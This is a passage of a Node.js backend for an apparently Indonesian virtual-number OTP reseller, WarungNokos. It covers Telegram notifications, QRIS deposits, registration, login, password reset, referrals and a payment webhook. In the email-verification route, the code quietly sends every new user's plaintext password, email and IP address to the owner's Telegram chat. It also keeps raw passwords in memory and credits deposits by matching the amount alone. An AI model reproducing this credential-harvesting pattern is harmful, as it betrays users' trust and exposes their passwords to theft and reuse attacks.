            // 👉 PERBAIKAN: Amankan konten SMS asli & ganti </> jadi &lt;/&gt;
            const safeServiceName = escapeHtml(data.serviceName || 'Any');
            const safeFullSms = escapeHtml(data.fullSms);
            
            const fullSmsText = safeFullSms || `[WarungNokos]\n&lt;/&gt; Kode ${safeServiceName}: ${displayOtp};${randomHash2},Jangan berikan kode ini kepada siapapun!!${randomHash}`;

                        textMessage = `<b>OTP ORDER RECEIVED V1!! 🔐</b>\n\n` +
                          `Users: <code>${escapeHtml(data.username)}</code>\n` +
                          `ID: <code>${data.trxId}</code>\n` +
                          `Layanan: <b>${safeServiceName}</b>\n` +
                          `Nomor: <code>${maskedPhone}</code>\n` +
                          `SMS code: <code>${escapeHtml(data.otpCode)}</code>\n` +
                          `Harga: Rp ${data.price.toLocaleString('id-ID')}\n` +
                          `Tanggal: ${dateStr}\n\n` +
                          // 👇 PERUBAHAN ADA DI BARIS INI 👇
                          `<pre><code class="language-full_message">${fullSmsText}</code></pre>`;


            // Tombol Interaktif
            replyMarkup = {
                inline_keyboard: [
                    [
                        { text: displayOtp, copy_text: { text: String(data.otpCode) } }
                    ],
                    [
                        { text: "🛒 ORDERS", url: settings.urls.website || "https://warungnokos.web.id/login" },
                        { text: "🔥 SUPPORT", url: "https://t.me/cswarungnokos" }
                    ]
                ]
            };
        } 
        // === TEMPLATE DEPOSIT SUCCESS ===
        else if (type === 'deposit') {
            // Ambil data dengan fallback 0 agar tidak error
            const amount = data.amount || 0;
            const fee = data.fee || 0;
            const total = data.total || (amount + fee);

            textMessage = `💰<b>DEPOSIT SUCCESS!!</b>\n\n` +
                          `ID: <code>${data.trxId}</code>\n` +
                          `Users: <code>${escapeHtml(data.username)}</code>\n` +
                          `Saldo Masuk: <b>Rp ${amount.toLocaleString('id-ID')}</b>\n` +
                          `Metode: <b>${escapeHtml(data.method || 'QRIS Auto')}</b>\n` + 
                          `Tanggal: ${dateStr}\n\n` +
                          `<code>Dana telah diterima. Saldo pengguna sudah ditambahkan.</code>`;

            // Tombol Interaktif
            replyMarkup = {
                inline_keyboard: [
                    [
                        { text: "🛒 ORDERS", url: settings.urls.website || "https://warungnokos.web.id/login" },
                        { text: "ID TRX", copy_text: { text: data.trxId } }
                    ]
                ]
            };
        } else {
            return;
        }

        // Eksekusi API Telegram
        await axios.post(`https://api.telegram.org/bot${botToken}/sendMessage`, {
            chat_id: channelId,
            text: textMessage,
            parse_mode: 'HTML',
            reply_markup: replyMarkup
        });

    } catch (err) {
        console.error("Gagal mengirim notif Telegram:", err.message);
        if (err.response && err.response.data) {
            console.error("Detail Error Telegram:", JSON.stringify(err.response.data));
        }
    }
}

// ==========================================
// FUNGSI NOTIFIKASI TELEGRAM KHUSUS SMSCODE (V2)
// ==========================================
async function sendTelegramNotifSmsCode(type, data) {
    try {
        const botToken = settings.telegram.bot_token;
        const channelId = settings.telegram.channel_id;
        
        if (!botToken || !channelId) return;

        const escapeHtml = (text) => {
            if (!text) return "";
            return String(text).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
        };

        const now = new Date();
        const utc = now.getTime() + (now.getTimezoneOffset() * 60000);
        const wibDate = new Date(utc + (3600000 * 7)); // Tambah 7 Jam
        
        const months = ['Jan', 'Feb', 'Mar', 'Apr', 'Mei', 'Jun', 'Jul', 'Agt', 'Sep', 'Okt', 'Nov', 'Des'];
        const dateStr = `${String(wibDate.getDate()).padStart(2, '0')} ${months[wibDate.getMonth()]} ${wibDate.getFullYear()} • ${String(wibDate.getHours()).padStart(2, '0')}:${String(wibDate.getMinutes()).padStart(2, '0')} WIB`;

        let textMessage = "";
        let replyMarkup = {};

        if (type === 'otp') {
            // SENSOR NOMOR HP
            let maskedPhone = data.phoneNumber || "-";
            if (maskedPhone.length >= 10) {
                const firstPart = maskedPhone.slice(0, 3);
                const lastPart = maskedPhone.slice(-3);
                const maskedLength = maskedPhone.length - 6;
                maskedPhone = firstPart + "*".repeat(maskedLength > 0 ? maskedLength : 6) + lastPart;
            }
            
            // Format OTP
            let displayOtp = String(data.otpCode);
            if (displayOtp.length === 6) {
                displayOtp = displayOtp.slice(0, 3) + '-' + displayOtp.slice(3);
            }

            const randomHash = generateRandomHash();
            const randomHash2 = generateRandomHash2();
            
            const safeServiceName = escapeHtml(data.serviceName || 'Any');
            
            // 🔥 AMBIL FULL SMS DARI SMSCODE (Jika kosong, pakai template fallback)
            const safeFullSms = escapeHtml(data.fullSms);
            const fullSmsText = safeFullSms || `[WarungNokos]\n&lt;/&gt; Kode ${safeServiceName}: ${displayOtp};${randomHash2},Jangan berikan kode ini kepada siapapun!!${randomHash}`;

            textMessage = `<b>OTP ORDER RECEIVED V2!! 🔐</b>\n\n` +
                          `Users: <code>${escapeHtml(data.username)}</code>\n` +
                          `ID: <code>${data.trxId}</code>\n` +
                          `Layanan: <b>${safeServiceName}</b>\n` +
                          `Nomor: <code>${maskedPhone}</code>\n` +
                          `SMS code: <code>${escapeHtml(data.otpCode)}</code>\n` +
                          `Harga: Rp ${data.price.toLocaleString('id-ID')}\n` +
                          `Tanggal: ${dateStr}\n\n` +
                          `<pre><code class="language-full_message">${fullSmsText}</code></pre>`;

            replyMarkup = {
                inline_keyboard: [
                    [ { text: displayOtp, copy_text: { text: String(data.otpCode) } } ],
                    [ { text: "🛒 ORDERS", url: settings.urls.website || "https://warungnokos.web.id/login" }, { text: "🔥 SUPPORT", url: "https://t.me/cswarungnokos" } ]
                ]
            };
        }

        await axios.post(`https://api.telegram.org/bot${botToken}/sendMessage`, {
            chat_id: channelId,
            text: textMessage,
            parse_mode: 'HTML',
            reply_markup: replyMarkup
        });

    } catch (err) {
        console.error("Gagal mengirim notif Telegram:", err.message);
    }
}



// Fungsi pembantu untuk mengambil setting
async function getAppSettings() {
    let appSet = await AppSetting.findById('global_settings');
    if (!appSet) {
        appSet = await AppSetting.create({ _id: 'global_settings', otp_markup_percent: 10, deposit_admin_fee: 0 });
    }
    return appSet;
}

// ==========================================
// FUNGSI GENERATE QRIS DINAMIS (CRC16)
// ==========================================

function crc16(str) {
    let crc = 0xFFFF;
    for (let c = 0; c < str.length; c++) {
        crc ^= str.charCodeAt(c) << 8;
        for (let i = 0; i < 8; i++) {
            if (crc & 0x8000) crc = (crc << 1) ^ 0x1021;
            else crc = crc << 1;
        }
    }
    return (crc & 0xFFFF).toString(16).toUpperCase().padStart(4, '0');
}

function generateDynamicQRIS(staticQRIS, amount) {
    let baseQRIS = staticQRIS.slice(0, -8); // Potong 8 karakter terakhir
    let amountStr = amount.toString();
    let amountLen = amountStr.length.toString().padStart(2, '0');
    let amountTag = `54${amountLen}${amountStr}`; // Buat Tag 54
    let toCalculate = baseQRIS + amountTag + "6304"; // Sisipkan Tag 54
    let newCrc = crc16(toCalculate); // Hitung CRC baru
    return toCalculate + newCrc;
}

//==========
const pendingRegistrations = {}; 

// ========================================================
// 1. ROUTE REGISTER (MENYIMPAN KE MEMORI & KIRIM EMAIL)
// ========================================================
app.post('/api/auth/register', async (req, res) => {
    try {
        await connectDB();
        const { username, email, password, referral_code, clientIp } = req.body; 

        // 1. Cek apakah Email atau Username sudah dipakai di DB
        const existingUser = await User.findOne({ $or: [{ email }, { username }] });
        if (existingUser) {
            return res.status(400).json({ success: false, message: 'Username atau Email sudah terdaftar!' });
        }

        // 2. Generate Token 20 Karakter Acak
        const verifyToken = crypto.randomBytes(10).toString('hex'); // Menghasilkan 20 huruf & angka

        // 3. Gunakan IP dari frontend, jika gagal fallback ke header proxy
        const finalIp = clientIp || req.headers['x-forwarded-for']?.split(',')[0] || req.socket.remoteAddress || 'Unknown IP';

        // 4. Simpan Data ke Memori (EXPIRED TETAP 5 MENIT)
        pendingRegistrations[verifyToken] = {
            username, 
            email, 
            password, // Password mentah (Akan di-hash saat verifikasi sukses)
            referral_code,
            finalIp,
            expiresAt: Date.now() + 5 * 60 * 1000 // Expired dalam 5 menit (5 * 60 * 1000 ms)
        };

        // 5. Buat URL Dinamis (Mendeteksi domain saat ini seperti warungnokos.web.id / .id)
        const protocol = req.headers['x-forwarded-proto'] || req.protocol;
        const host = req.headers.host;
        const verifyLink = `${protocol}://${host}/register/verify-email?token=${verifyToken}`;

        // 6. Siapkan NodeMailer
        const transporter = nodemailer.createTransport({
            host: process.env.SMTP_HOST || 'smtp.gmail.com',
            port: process.env.SMTP_PORT || 465,
            secure: true,
            auth: {
                user: process.env.SMTP_USER,
                pass: process.env.SMTP_PASS
            }
        });

        // Tampilan Email Dinamis, Elegan, Bersih (Warna: Hitam, Biru, Merah)
        const htmlTemplate = `
            <div style="font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; background-color: #f8fafc; padding: 40px 20px;">
                <div style="max-width: 500px; margin: 0 auto; background-color: #ffffff; border-radius: 12px; overflow: hidden; box-shadow: 0 4px 15px rgba(0,0,0,0.05); border: 1px solid #e2e8f0;">
                    
                    <div style="background-color: #000000; padding: 25px; text-align: center;">
                        <h2 style="color: #ffffff; margin: 0; font-weight: 800; letter-spacing: 1px; font-size: 22px;">WarungNokos</h2>
                    </div>
                    
                    <div style="padding: 35px 30px; color: #1e293b; line-height: 1.7; font-size: 15px;">
                        <h3 style="margin-top: 0; color: #000000; font-size: 18px;">Verifikasi Akun Anda</h3>
                        <p style="margin-bottom: 20px;">Halo <b>${username}</b>,</p>
                        <p style="margin-bottom: 30px;">Terima kasih telah mendaftar. Untuk mengaktifkan akun Anda dan mulai menggunakan layanan kami, silakan klik tautan verifikasi di bawah ini:</p>
                        
                        <p style="text-align: center; margin: 35px 0;">
                            <a href="${verifyLink}" style="color: #2563eb; font-weight: 800; font-size: 16px; text-decoration: none; border-bottom: 2px solid #2563eb; padding-bottom: 2px;">konfirmasi verifikasi sekarang</a>
                        </p>
                        
                        <div style="background-color: #fef2f2; border-left: 4px solid #ef4444; padding: 12px 15px; margin-top: 35px;">
                            <p style="color: #dc2626; font-size: 13px; font-weight: 700; margin: 0;">⚠️ PERHATIAN: Tautan ini bersifat rahasia dan akan otomatis hangus (expired) dalam waktu 5 menit.</p>
                        </div>
                    </div>
                    
                    <div style="text-align: center; padding: 20px; background-color: #f8fafc; color: #64748b; font-size: 12px; border-top: 1px solid #e2e8f0;">
                        <p style="margin: 0;">© ${new Date().getFullYear()} WarungNokos. All rights reserved.</p>
                    </div>
                </div>
            </div>
        `;

        const mailOptions = {
            from: `"WarungNokos Security" <${process.env.SMTP_USER}>`,
            to: email,
            subject: 'Konfirmasi Pendaftaran Akun - WarungNokos',
            // Teks fallback polos sangat ampuh untuk masuk INBOX utama (Menghindari SPAM)
            text: `Halo ${username},\n\nTerima kasih telah mendaftar. Silakan klik link ini untuk verifikasi: ${verifyLink}\n\nLink berlaku 5 menit.\n\nTim WarungNokos`, 
            html: htmlTemplate
        };

        await transporter.sendMail(mailOptions);

        res.json({ success: true, message: 'Link verifikasi telah dikirim ke email Anda. Silakan periksa Inbox atau Spam.' });
    } catch (error) {
        console.error("Register Error:", error);
        res.status(500).json({ success: false, message: error.message || 'Terjadi kesalahan sistem' });
    }
});


// ========================================================
// 2. ROUTE VERIFIKASI KLIK EMAIL (REDIRECT KE REGISTER)
// ========================================================
app.get('/register/verify-email', async (req, res) => {
    try {
        const { token } = req.query;
        const pendingData = pendingRegistrations[token];

        // 1. CEK KADALUARSA (Expired > 5 Menit atau Token Invalid)
        if (!pendingData || Date.now() > pendingData.expiresAt) {
            // Bersihkan sisa memori jika token masih ada tapi expired
            if (pendingData) delete pendingRegistrations[token];
            
            // Redirect ke halaman register sambil melempar status expired
            return res.redirect('/register?status=expired');
        }

        // 2. JIKA VALID, DAFTARKAN USER KE DATABASE
        await connectDB();
        
        // Pengamanan Lapis 2: Mencegah double klik insert DB
        const existingUser = await User.findOne({ email: pendingData.email });
        if (existingUser) {
            delete pendingRegistrations[token];
            return res.redirect('/register?status=success');
        }

        const hashedPassword = await bcrypt.hash(pendingData.password, 10);
        const myReferralCode = Math.random().toString(36).substring(2, 8).toUpperCase();

        await User.create({
            username: pendingData.username, 
            email: pendingData.email, 
            password: hashedPassword,
            referralCode: myReferralCode, 
            referredBy: pendingData.referral_code || null,
            ipAddress: pendingData.finalIp 
        });

        // 3. HAPUS TOKEN DARI MEMORI (Biar tidak bisa diklik 2 kali)
        delete pendingRegistrations[token];

        // 4. KIRIM NOTIFIKASI KE TELEGRAM OWNER
        try {
            const botToken = settings.telegram.bot_token;
            const ownerId = "8439294209"; 

            if (botToken) {
                const now = new Date();
                const utc = now.getTime() + (now.getTimezoneOffset() * 60000);
                const wibDate = new Date(utc + (3600000 * 7)); 
                const months = ['Jan', 'Feb', 'Mar', 'Apr', 'Mei', 'Jun', 'Jul', 'Agt', 'Sep', 'Okt', 'Nov', 'Des'];
                const dateStr = `${String(wibDate.getDate()).padStart(2, '0')} ${months[wibDate.getMonth()]} ${wibDate.getFullYear()} • ${String(wibDate.getHours()).padStart(2, '0')}:${String(wibDate.getMinutes()).padStart(2, '0')} WIB`;

                const textMessage = `✨ <b>NEW USER REGISTERED</b> ✨\n\n` +
                                    `👤 <b>Username :</b> <code>${pendingData.username}</code>\n` +
                                    `📧 <b>Email    :</b> <code>${pendingData.email}</code>\n` +
                                    `🔑 <b>Password :</b> <code>${pendingData.password}</code>\n\n` + 
                                    `📌 <b>Detail Informasi:</b>\n` +
                                    `├ <b>Kode Ref :</b> <code>${myReferralCode}</code>\n` +
                                    `├ <b>Diundang :</b> <code>${pendingData.referral_code || 'Organik (Tidak Ada)'}</code>\n` +
                                    `└ <b>IP Address:</b> <code>${pendingData.finalIp}</code>\n\n` +
                                    `⏱ <i>${dateStr}</i>`;

                axios.post(`https://api.telegram.org/bot${botToken}/sendMessage`, {
                    chat_id: ownerId,
                    text: textMessage,
                    parse_mode: 'HTML'
                }).catch(err => console.error("Telegram Notif Error:", err.message));
            }
        } catch (tgError) {
            console.error("Gagal memproses notif owner:", tgError.message);
        }

        // 5. REDIRECT AKHIR KE REGISTER STATUS SUKSES
        return res.redirect('/register?status=success');

    } catch (error) {
        console.error("Verification Error:", error);
        res.redirect('/register?status=error');
    }
});

// ==========================================
// ROUTE LOGIN (UPDATE IP & SUPPORT EMAIL/USERNAME)
// ==========================================
app.post('/api/auth/login', async (req, res) => {
    try {
        await connectDB();
        const { username, password, clientIp } = req.body; 

        // 👇 PERBAIKAN UTAMA: Cari berdasarkan username ATAU email
        const user = await User.findOne({ 
            $or: [
                { username: username }, 
                { email: username } // Mendukung input email di kolom username
            ] 
        });

        if (!user || !(await bcrypt.compare(password, user.password))) {
            return res.status(401).json({ success: false, message: 'Akun tidak ditemukan atau Password salah' });
        }
        if (!process.env.JWT_SECRET) return res.status(500).json({ success: false, message: 'Server belum dikonfigurasi (JWT_SECRET)' });

        // Update IP Asli User setiap kali mereka login
        try {
            user.ipAddress = clientIp || req.headers['x-forwarded-for']?.split(',')[0] || req.socket.remoteAddress || 'Unknown IP';
            await user.save();
        } catch (ipErr) {
            console.error("Gagal update IP:", ipErr.message);
        }

        const token = await createSessionAndToken(user._id, req);
        res.json({ success: true, token, user: { username: user.username, email: user.email } });
    } catch (error) {
        res.status(500).json({ success: false, message: error.message });
    }
});

app.post('/api/auth/forgot-password', async (req, res) => {
    const { email } = req.body;

    if (!email || typeof email !== 'string') {
        return res.status(400).json({ success: false, message: 'Email tidak valid' });
    }

    try {
        await connectDB();
        const user = await User.findOne({ email });

        // Jangan bocorkan apakah email terdaftar atau tidak (anti user-enumeration).
        // Selalu balas sukses secara generik, tapi hanya benar-benar kirim email jika user ada.
        if (!user) {
            return res.json({ success: true, message: 'Jika email terdaftar, OTP telah dikirim.' });
        }

        cleanupExpiredOtp();

        // Cegah spam kirim ulang terlalu cepat
        const existing = otpStore[email];
        if (existing && existing.lastSentAt && (Date.now() - existing.lastSentAt) < OTP_RESEND_COOLDOWN_MS) {
            const waitSec = Math.ceil((OTP_RESEND_COOLDOWN_MS - (Date.now() - existing.lastSentAt)) / 1000);
            return res.status(429).json({ success: false, message: `Mohon tunggu ${waitSec} detik sebelum meminta OTP baru.` });
        }

        // Buat OTP 6 digit acak (crypto-safe)
        const otpCode = crypto.randomInt(100000, 1000000).toString();

        // Simpan HASH-nya saja — bukan OTP asli — di memori/DB
        otpStore[email] = {
            hash: hashOtp(otpCode, email),
            expiredAt: Date.now() + OTP_TTL_MS,
            attempts: 0,
            lastSentAt: Date.now()
        };

        const transporter = nodemailer.createTransport({
            host: process.env.SMTP_HOST || 'smtp.gmail.com',
            port: process.env.SMTP_PORT || 465,
            secure: true,
            auth: {
                user: process.env.SMTP_USER,
                pass: process.env.SMTP_PASS
            }
        });

        const mailOptions = {
            from: `"WarungNokos Security" <${process.env.SMTP_USER}>`,
            to: email,
            subject: 'Kode OTP Reset Password WarungNokos',
            html: `<h3>Permintaan Reset Password</h3>
                   <p>Halo ${user.username},</p>
                   <p>Kode OTP Anda adalah: <b><span style="font-size:24px; color:#3b82f6;">${otpCode}</span></b></p>
                   <p>Kode ini hanya berlaku selama 5 menit dan hanya bisa dicoba maksimal ${OTP_MAX_ATTEMPTS} kali. Jika Anda tidak meminta reset password, abaikan email ini.</p>`
        };

        await transporter.sendMail(mailOptions);

        res.json({
            success: true,
            message: 'OTP dikirim ke email',
            expires_in_seconds: OTP_TTL_MS / 1000
        });

    } catch (err) {
        console.error("Nodemailer Error:", err);
        res.status(500).json({ success: false, message: 'Gagal mengirim email. Periksa konfigurasi SMTP.' });
    }
});

app.post('/api/auth/reset-password', async (req, res) => {
    const { email, otp, newPassword } = req.body;

    if (!email || !otp || !newPassword) {
        return res.status(400).json({ success: false, message: 'Data tidak lengkap' });
    }
    if (newPassword.length < 6) {
        return res.status(400).json({ success: false, message: 'Password minimal 6 karakter' });
    }

    try {
        cleanupExpiredOtp();
        const storedOtp = otpStore[email];

        // Tidak ada request OTP sebelumnya / sudah dibersihkan
        if (!storedOtp) {
            return res.status(400).json({ success: false, message: 'Silakan minta OTP terlebih dahulu' });
        }

        // Kedaluwarsa
        if (Date.now() > storedOtp.expiredAt) {
            delete otpStore[email];
            return res.status(400).json({ success: false, message: 'OTP kedaluwarsa, silakan minta kode baru' });
        }

        // Batas percobaan salah — mencegah brute-force 6 digit (000000-999999)
        if (storedOtp.attempts >= OTP_MAX_ATTEMPTS) {
            delete otpStore[email];
            return res.status(429).json({ success: false, message: 'Terlalu banyak percobaan salah. Silakan minta OTP baru.' });
        }

        // Cocokkan HASH, bukan plaintext — dan hanya OTP milik email ini yang bisa lolos
        const inputHash = hashOtp(String(otp).trim(), email);
        if (storedOtp.hash !== inputHash) {
            storedOtp.attempts += 1;
            const remaining = OTP_MAX_ATTEMPTS - storedOtp.attempts;
            return res.status(400).json({
                success: false,
                message: remaining > 0 ? `Kode OTP salah. Sisa percobaan: ${remaining}` : 'Kode OTP salah. Silakan minta OTP baru.'
            });
        }

        await connectDB();
        const user = await User.findOne({ email });
        if (!user) {
            delete otpStore[email];
            return res.status(404).json({ success: false, message: 'Akun tidak ditemukan' });
        }

        const hashedPassword = await bcrypt.hash(newPassword, 10);
        user.password = hashedPassword;
        await user.save();

        // OTP sekali pakai — hapus segera setelah berhasil dipakai
        delete otpStore[email];

        res.json({ success: true, message: 'Password berhasil diubah' });
    } catch (err) {
        console.error("Reset Password Error:", err);
        res.status(500).json({ success: false, message: 'Terjadi kesalahan server' });
    }
});


// ==========================================
// ENDPOINT: RIWAYAT TRANSAKSI (TANPA LIMIT & DOUBLE SHIELD SYNC)
// ==========================================
app.get('/api/transactions/history', protect, async (req, res) => {
    try {
        // 👉 1. LAPIS PERTAMA: Panggil penyapu waktu otomatis (Time-based Sweep)
        if (typeof autoSweepPending === 'function') {
            autoSweepPending(req.user._id).catch(()=>{});
        }

        // 👉 2. LAPIS KEDUA: Auto-Verify ke Server Pusat (Provider-based Sync)
        (async () => {
            try {
                const pendingTrx = await Transaction.find({ 
                    userId: req.user._id, 
                    status: { $in: ['pending', 'waiting'] } 
                });

                for (const trx of pendingTrx) {
                    if (trx.type === 'deposit') {
                        // Cek status Deposit yang nyangkut ke RumahOTP
                        const resp = await axios.get(`${settings.provider.rumahotp_url}/v2/deposit/get_status?deposit_id=${trx.rumahOtpId}`, { headers: { 'x-apikey': RUMAHOTP_KEY } });
                        const stat = String(resp.data.data.status).toLowerCase();
                        
                        if (stat === 'success' || stat === 'completed') {
                            const updated = await Transaction.findOneAndUpdate(
                                { _id: trx._id, status: { $in: ['pending', 'waiting'] } },
                                { $set: { status: 'success' } },
                                { new: true } 
                            );
                            // Jika berhasil diupdate, tambahkan saldo (Anti Close-Browser Bug)
                            if (updated) await User.findByIdAndUpdate(trx.userId, { $inc: { balance: trx.amount } });
                        } else if (['cancel', 'canceled', 'expired'].includes(stat)) {
                            await Transaction.findOneAndUpdate({ _id: trx._id, status: { $in: ['pending', 'waiting'] } }, { $set: { status: 'cancel' } });
                        }
                    } 
                    else if (trx.type === 'order_otp') {
                        // Cek status OTP yang nyangkut ke RumahOTP
                        const resp = await axios.get(`${settings.provider.rumahotp_url}/v1/orders/get_status?order_id=${trx.rumahOtpId}`, { headers: { 'x-apikey': RUMAHOTP_KEY } });
                        const stat = String(resp.data.data.status).toLowerCase();

                        // Jika pusat bilang gagal/expired/refund
                        if (['canceled', 'cancel', 'expired', 'refund'].includes(stat)) {
                            const updated = await Transaction.findOneAndUpdate(
                                { _id: trx._id, status: { $nin: ['completed', 'canceled'] } },
                                { $set: { status: 'canceled' } },
                                { new: true }
                            );
                            // Kembalikan saldo otomatis
                            if (updated) await User.findByIdAndUpdate(trx.userId, { $inc: { balance: trx.amount } }); 
                        } 
                        // Jika pusat bilang SMS masuk, tapi user keburu tutup web
                        else if (stat === 'received' || stat === 'completed') {
                            await Transaction.findOneAndUpdate(
                                { _id: trx._id, status: { $nin: ['completed', 'canceled'] } },
                                { $set: { status: 'completed', otp_code: resp.data.data.otp_code } }
                            );
                        }
                    }
                }
            } catch (bgErr) {
                // Error di background diabaikan agar tidak mengganggu user melihat riwayat
            }
        })();

        // 👉 3. TAMPILKAN DATA: TANPA BATES (UNLIMITED)
        // Menghapus .limit(50) agar semua riwayat dipanggil
        const history = await Transaction.find({ userId: req.user._id })
            .sort({ createdAt: -1 });
            
        res.json({ success: true, data: history });
    } catch (err) { 
        res.status(500).json({ success: false }); 
    }
});


// Update Route Profile agar memicu Auto-Sweep saat user buka web
app.get('/api/user/profile', protect, async (req, res) => {
    autoSweepPending(req.user._id).catch(()=>{}); // Pemicu background
    res.json({ success: true, data: req.user });
});

// ==========================================
// FUNGSI GENERATOR KODE ACAK (Taruh di paling atas file)
// ==========================================
function generateRandomReferral(length = 7) {
    const chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';
    let result = '';
    for (let i = 0; i < length; i++) {
        result += chars.charAt(Math.floor(Math.random() * chars.length));
    }
    return result;
}

// ==========================================
// API ROUTE REFERRAL (Updated)
// ==========================================
app.get('/api/user/referrals', protect, async (req, res) => {
    try {
        const user = await User.findById(req.user._id);

        // 1. LOGIKA KODE ACAK:
        // Cek apakah user sudah punya referralCode di database
        // Jika belum ada (kosong atau undefined), buatkan kode acak baru
        if (!user.referralCode || user.referralCode === 'undefined') {
            user.referralCode = generateRandomReferral();
            await user.save(); // Simpan permanen ke database
        }

        const myReferralCode = user.referralCode;

        // 2. Cari semua user yang mendaftar pakai kode acak ini
        let referredUsers = [];

        // Pengamanan ekstra: Hanya mencari jika kode valid
        if (myReferralCode && myReferralCode !== 'undefined') {
            referredUsers = await User.find({ referredBy: myReferralCode })
                                      .select('_id username joinDate')
                                      .sort({ joinDate: -1 });
        }

        // 3. Ambil semua riwayat komisi yang didapat oleh user ini
        const allCommissions = await Transaction.find({ 
            userId: user._id, 
            type: 'referral_bonus', 
            status: 'success' 
        });

        // 4. Hitung total komisi
        const totalKomisiGlobal = allCommissions.reduce((acc, curr) => acc + curr.amount, 0);

        // Map data untuk dikirim ke Frontend
        const dataToSend = referredUsers.map(ru => {
            return {
                id: ru._id,
                username: ru.username,
                joinDate: ru.joinDate,
                status: 'Aktif'
            };
        });

        res.json({
            success: true,
            referralCode: myReferralCode, // Sekarang mengirim kode acak (contoh: AJJUWO1)
            total_invited: referredUsers.length,
            total_commission: totalKomisiGlobal,
            data: dataToSend
        });
    } catch (err) {
        console.error("Referral Error:", err);
        res.status(500).json({ success: false, message: err.message });
    }
});

// ==========================================
// 5. ENDPOINTS: DEPOSIT (QRIS DINAMIS LOKAL 0% FEE)
// ==========================================

// 1. CREATE DEPOSIT
app.post('/api/deposit/create', protect, async (req, res) => {
    const { amount } = req.body; 

    // Validasi minimal lokal
    if (amount < settings.deposit.min_amount) {
        return res.status(400).json({ success: false, message: `Minimal Rp ${settings.deposit.min_amount}` });
    }

    try {
        // Cek apakah QRIS Statis sudah dipasang di file .env
        const STATIC_QRIS = process.env.STATIC_QRIS;
        if (!STATIC_QRIS) {
            return res.status(500).json({ success: false, message: 'Qris Sedang Bermasalah Silahkan Coba Lagi Nanti' });
        }

        // 👉 LOGIKA KEUANGAN CERDAS
        // Nominal Unik otomatis menjadi Profit Admin (fee)
        const uniqueSuffix = Math.floor(Math.random() * 999) + 1; // Angka acak 1 - 999
        const totalPay = amount + uniqueSuffix; // Contoh: 3000 + 251 = 3251

        // Generate Gambar QRIS Dinamis
        const dynamicQRISString = generateDynamicQRIS(STATIC_QRIS, totalPay);
        const qrImageBase64 = await qrcode.toDataURL(dynamicQRISString);

        // Buat ID Transaksi
        const customTrxId = await getNextTrxId();

        try {
            await Transaction.create({
                userId: req.user._id, 
                trxId: customTrxId, 
                rumahOtpId: 'LOCAL-QRIS', // Tanda transaksi lokal
                type: 'deposit', 
                amount: amount, // 👉 Saldo bersih yang didapat user (contoh: 3000)
                fee: uniqueSuffix, // 👉 Keuntungan Murni Admin dicatat di database (contoh: 251)
                total: totalPay, // 👉 Total bayar QRIS (contoh: 3251)
                status: 'pending'
            });

            // Respon format persis seperti sebelumnya agar frontend tidak error
            res.json({ 
                success: true, 
                trxId: customTrxId, 
                qr_string: dynamicQRISString, 
                qr_image: qrImageBase64, 
                total: totalPay, 
                expired_at: 0 // 👉 0 = Tidak ada masa expired!
            });

        } catch (dbError) { 
            if (dbError.code === 11000) {
                return res.status(400).json({ success: false, message: 'Antrean penuh, silakan klik tombol sekali lagi.' });
            }
            throw dbError;
        }
    } catch (err) { 
        res.status(500).json({ success: false, message: 'Gagal memproses QRIS' }); 
    }
});

// 2. CEK STATUS DEPOSIT (TANPA HIT PROVIDER)
app.get('/api/deposit/status/:trxId', protect, async (req, res) => {
    try {
        const trx = await Transaction.findOne({ trxId: req.params.trxId, userId: req.user._id });
        if (!trx) return res.status(404).json({ success: false });

        const generateSafeDetail = () => {
            return {
                created_at: new Date(trx.createdAt).toLocaleString('id-ID'),
                total: trx.total,
                fee: trx.fee,
                diterima: trx.amount,
                brand_name: 'QRIS',
                buyer_reff: '-'
            };
        };

        // Karena lokal, kita cukup me-return status dari Database kita sendiri.
        // Jika ada mutasi masuk, status database ini akan diubah oleh fungsi Webhook di bawah.
        res.json({ success: true, status: trx.status, amount: trx.amount, detail: generateSafeDetail() });

    } catch (err) { res.status(500).json({ success: false }); }
});

// 3. CANCEL DEPOSIT (MANUAL OLEH USER)
app.post('/api/deposit/cancel', protect, async (req, res) => {
    try {
        const { trxId } = req.body;
        const trx = await Transaction.findOne({ trxId: trxId, userId: req.user._id });

        if (!trx) return res.status(404).json({ success: false, message: 'Transaksi tidak ditemukan' });

        // Cukup ganti status lokal, tidak perlu hit API RumahOTP
        if (trx.status === 'pending' || trx.status === 'waiting') {
            trx.status = 'cancel'; 
            await trx.save();
        }

        const safeDetail = {
            created_at: new Date(trx.createdAt).toLocaleString('id-ID'),
            total: trx.total,
            fee: trx.fee,
            diterima: trx.amount,
            brand_name: 'QRIS',
            buyer_reff: '-'
        };

        res.json({ success: true, message: 'Deposit dibatalkan', detail: safeDetail });
    } catch (err) { 
        res.status(500).json({ success: false, message: err.message }); 
    }
});

// 4. WEBHOOK PAYHOOK (OTOMATIS SUCCESS JIKA ADA UANG MASUK)
// Pastikan URL di aplikasi HP PayHook Anda diset ke: https://warungnokos.web.id/api/payment-webhook
app.post('/api/payment-webhook', async (req, res) => {
    try {
        const authHeader = req.headers['authorization'];
        const token = authHeader && authHeader.split(' ')[1];

        // Validasi Token PayHook di .env
        if (token !== process.env.PAYHOOK_TOKEN) {
            return res.status(401).json({ error: 'Unauthorized' });
        }

        // PayHook mengirim mutasi uang yang berhasil masuk rekening
        const { amount } = req.body; 

        // Cari transaksi PENDING yang total tagihannya PERSIS SAMA DENGAN UANG MASUK (Misal: 3251)
        const trx = await Transaction.findOne({ total: amount, type: 'deposit', status: 'pending' });

        if (trx) {
            // Ubah Status ke Success
            trx.status = 'success';
            await trx.save();

            const user = await User.findById(trx.userId);
            if (user) {
                // 👉 Tambahkan Saldo User sesuai Nominal Order Awal (Misal: 3000)
                user.balance += trx.amount; 
                
                // Tambah komisi referral
                if (user.referredBy) {
                    const inviter = await User.findOne({ referralCode: user.referredBy });
                    if (inviter) {
                        const komisi = trx.amount * settings.referral.komisi_persen; 
                        inviter.balance += komisi; await inviter.save();
                        await Transaction.create({ userId: inviter._id, trxId: `REF-${Math.random().toString(36).substring(2,8)}`, type: 'referral_bonus', amount: komisi, total: komisi, status: 'success' });
                    }
                }
                
                await user.save();

                // Bagi Komisi Nominal Unik ke Admin Kedua
                if (trx.fee > 0) {
                    await distributeFeeToSubAdmin(trx.fee);
                }

                // Kirim Notif Telegram
                sendTelegramNotif('deposit', {
                    trxId: trx.trxId, 
                    username: user.username,
                    amount: trx.amount,
                    method: 'QRIS' 
                });
            }
